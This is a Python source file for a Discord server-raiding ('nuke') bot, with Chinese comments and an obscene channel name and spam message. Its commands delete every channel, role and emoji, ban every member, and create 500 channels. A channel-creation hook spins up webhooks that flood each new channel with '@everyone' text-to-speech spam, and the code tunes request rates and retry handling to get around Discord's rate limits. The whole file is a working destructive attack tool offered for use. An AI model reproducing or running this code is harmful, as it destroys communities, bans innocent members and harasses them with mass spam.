import asyncio
import random
import time

import aiohttp
import discord
from aiolimiter import AsyncLimiter
from discord.ext import commands
from discord.http import Route

# == config ==
command_prefix = "!"
command_name = "nuke"
dall_name = "dall"

channel_name = "吃我雞巴"
webhook_name = "幹垃圾群組"
spam_msg = "@everyone @here\n吃我雞巴"

webhook_max_attempts = 20

bot_max_rps = 48            # bot 自身請求上限
webhook_max_rps = 0         # webhook 發送上限，0 = 完全不限
webhook_create_rps = 0      # webhook 建立節奏，0 = 只靠額度檢查

# ============

bot = commands.Bot(command_prefix=command_prefix, intents=discord.Intents.all(), help_command=None)
token = ""

# ---- 分流限流：webhook 執行不吃 bot 的 48/s ----
bot_limiter = AsyncLimiter(max_rate=bot_max_rps, time_period=1)
webhook_limiter = AsyncLimiter(max_rate=webhook_max_rps, time_period=1) if webhook_max_rps else None
create_limiter = AsyncLimiter(max_rate=webhook_create_rps, time_period=1) if webhook_create_rps else None
_original_request = bot.http.request


def _is_webhook_exec(route):
    # /webhooks/{id}/{token} 才算；/channels/{id}/webhooks 是建立，走 bot_limiter
    return "/webhooks/" in (getattr(route, "path", "") or "")


async def rate_limited_request(*args, **kwargs):
    route = args[0] if args else kwargs.get("route")
    if _is_webhook_exec(route):
        if webhook_limiter is None:
            return await _original_request(*args, **kwargs)
        async with webhook_limiter:
            return await _original_request(*args, **kwargs)
    async with bot_limiter:
        return await _original_request(*args, **kwargs)


bot.http.request = rate_limited_request
# ------------------------------------------------


@bot.event
async def on_ready():
    print(f"您的炸群機器人 {bot.user} 已準備")
    print(f"清空成員/身分組/表情：{command_prefix}{dall_name}")
    print(f"頻道洗版：{command_prefix}{command_name}")


# ---- 刪除：先蒐集，再一次 gather ----

async def delete_channel(ctx):
    await asyncio.gather(
        *(c.delete() for c in list(ctx.guild.channels)),
        return_exceptions=True,
    )


async def delete_role(ctx):
    await asyncio.gather(
        *(r.delete() for r in ctx.guild.roles if not r.is_default()),
        return_exceptions=True,
    )


async def ban_member(ctx):
    await asyncio.gather(
        *(m.ban() for m in list(ctx.guild.members)),
        return_exceptions=True,
    )


async def delete_emoji(ctx):
    await asyncio.gather(
        *(e.delete() for e in list(ctx.guild.emojis)),
        return_exceptions=True,
    )


# ---- 建立 ----

async def create_channels(ctx):
    try:
        return await ctx.guild.create_text_channel(name=channel_name)
    except Exception as e:
        print(f"[建立頻道失敗] {e!r}")
        return None


async def extra(ctx):
    tasks = []
    for _ in range(500):
        tasks.append(asyncio.create_task(create_channels(ctx)))
    await asyncio.gather(*tasks, return_exceptions=True)


@bot.command(name=command_name)
async def nuke(ctx):
    await delete_channel(ctx)
    await asyncio.sleep(1)
    await extra(ctx)


@bot.command(name=dall_name)
async def dall(ctx):
    await asyncio.gather(
        delete_role(ctx),
        ban_member(ctx),
        delete_emoji(ctx),
    )


# ---- webhook 建立額度：先讀額度，有額度才建立 ----

_wh_create_lock = asyncio.Lock()
_wh_budget_remaining = None      # None = 尚未知，先放行一支探測
_wh_budget_reset_at = 0.0        # time.monotonic() 時間點


def _webhook_create_route(channel_id):
    return Route("POST", "/channels/{channel_id}/webhooks", channel_id=channel_id)


async def _read_webhook_budget(channel_id):
    """把伺服器回報的額度讀回來，不額外發請求。"""
    global _wh_budget_remaining, _wh_budget_reset_at
    buckets = getattr(bot.http, "_buckets", None)
    getter = getattr(buckets, "get_bucket", None)
    if getter is None:
        return
    try:
        try:
            bucket = await getter(_webhook_create_route(channel_id))
        except TypeError:
            bucket = await getter(_webhook_create_route(channel_id), key=None)
    except Exception:
        return

    remaining = getattr(bucket, "remaining", None)
    if remaining is None:
        return
    reset_after = float(getattr(bucket, "reset_after", 0.0) or 0.0)
    _wh_budget_remaining = remaining
    _wh_budget_reset_at = time.monotonic() + reset_after


async def _await_webhook_budget():
    """沒額度就睡到重置，不去白打一槍。"""
    global _wh_budget_remaining
    while True:
        if _wh_budget_remaining is None or _wh_budget_remaining > 0:
            return
        wait = _wh_budget_reset_at - time.monotonic()
        if wait <= 0:
            _wh_budget_remaining = None     # 窗口已過，放行一支重新探測
            return
        wait += random.uniform(0.2, 0.6)    # 抖動，避免同時醒來
        print(f"[額度] webhook 建立額度用盡，等 {wait:.2f}s")
        await asyncio.sleep(wait)


def _note_429(e):
    """把 429 的 Retry-After 當成新的額度窗口記下來。"""
    global _wh_budget_remaining, _wh_budget_reset_at
    try:
        wait = float(e.response.headers.get("Retry-After", 60))
    except Exception:
        wait = 60.0
    _wh_budget_remaining = 0
    _wh_budget_reset_at = time.monotonic() + wait
    return wait


# ---- webhook ----

async def _wait_429(name, e):
    try:
        wait = float(e.response.headers.get("Retry-After", 60))
    except Exception:
        wait = 60.0
    print(f"[429] {name} 等 {wait:.1f}s")
    await asyncio.sleep(wait)


async def create_webhook_with_retry(channel):
    attempts = 0

    while True:
        if channel.guild.get_channel(channel.id) is None:
            print(f"[跳過] {channel.name} 已被刪除")
            return None

        sleep_for = 0.0

        async with _wh_create_lock:                 # 一次只送一支
            if create_limiter is not None:
                async with create_limiter:          # 基本節奏
                    await _await_webhook_budget()   # 有額度才繼續
            else:
                await _await_webhook_budget()

            if channel.guild.get_channel(channel.id) is None:
                print(f"[跳過] {channel.name} 已被刪除（等待期間）")
                return None

            try:
                wh = await channel.create_webhook(name=webhook_name)

            except discord.RateLimited as e:
                sleep_for = 0.1
                print(f"[限流] {channel.name} 等 {_note_429(e):.2f}s")

            except discord.Forbidden:
                print(f"[放棄] {channel.name} 沒有建立 webhook 的權限")
                return None

            except discord.NotFound:
                print(f"[跳過] {channel.name} 已消失")
                return None

            except discord.HTTPException as e:
                if e.status == 429:
                    sleep_for = 0.1
                    print(f"[限流] {channel.name} 等 {_note_429(e):.2f}s")
                else:
                    attempts += 1
                    if attempts > webhook_max_attempts:
                        print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                        return None
                    print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
                    sleep_for = 1.0

            except (aiohttp.ClientError, asyncio.TimeoutError) as e:
                attempts += 1
                if attempts > webhook_max_attempts:
                    print(f"[放棄] {channel.name} 重試 {attempts} 次仍失敗：{e!r}")
                    return None
                print(f"[重試] {channel.name} {e!r}（第 {attempts} 次）")
                sleep_for = 1.0

            else:
                await _read_webhook_budget(channel.id)   # 讀回真實剩餘額度
                return wh

        await asyncio.sleep(sleep_for)


# ---- 洗版：一支 webhook 一個獨立迴圈 ----

async def spam(channel, wh_task=None):
    webhooks = []
    acquiring = 0
    stopped = False

    async def send_loop(wh):
        while not stopped:
            try:
                await wh.send(spam_msg, tts=True)   # 429 由 discord.py 自己睡自己重試
            except discord.NotFound:
                if wh in webhooks:
                    webhooks.remove(wh)
                print(f"[移除] {channel.name} 的 webhook 失效，重新建立")
                if not stopped:
                    asyncio.create_task(acquire())
                return
            except (discord.Forbidden, discord.HTTPException):
                await asyncio.sleep(1.0)
            except asyncio.CancelledError:
                raise
            except Exception:
                await asyncio.sleep(1.0)

    async def acquire(pre_task=None, counted=False):
        nonlocal acquiring
        if not counted:
            acquiring += 1
        try:
            wh = await (pre_task if pre_task is not None else create_webhook_with_retry(channel))
            if wh is not None and not stopped:
                webhooks.append(wh)
                print(f"[加入] {channel.name} 的 webhook 已加入發送（共 {len(webhooks)} 支）")
                asyncio.create_task(send_loop(wh))
        finally:
            acquiring -= 1

    # 第一支 webhook 由 on_guild_channel_create 在建立頻道當下就開跑
    if wh_task is not None:
        acquiring = 1
        asyncio.create_task(acquire(wh_task, counted=True))
    else:
        asyncio.create_task(acquire())

    # bot 自己只發第一輪，之後全靠 webhook
    try:
        await channel.send(spam_msg, tts=True)
    except (discord.NotFound, discord.Forbidden):
        stopped = True
        return

    # 監控：頻道沒了、或長期零 webhook 就收攤
    while not stopped:
        await asyncio.sleep(2)
        if channel.guild.get_channel(channel.id) is None:
            stopped = True
            break
        if not webhooks and acquiring == 0:
            asyncio.create_task(acquire())


@bot.event
async def on_guild_channel_create(channel):
    if not isinstance(channel, discord.TextChannel):
        return
    # 頻道一建立就立刻開建 webhook，跟洗版同時進行
    wh_task = asyncio.create_task(create_webhook_with_retry(channel))
    asyncio.create_task(spam(channel, wh_task))


if __name__ == "__main__":
    bot.run(token)
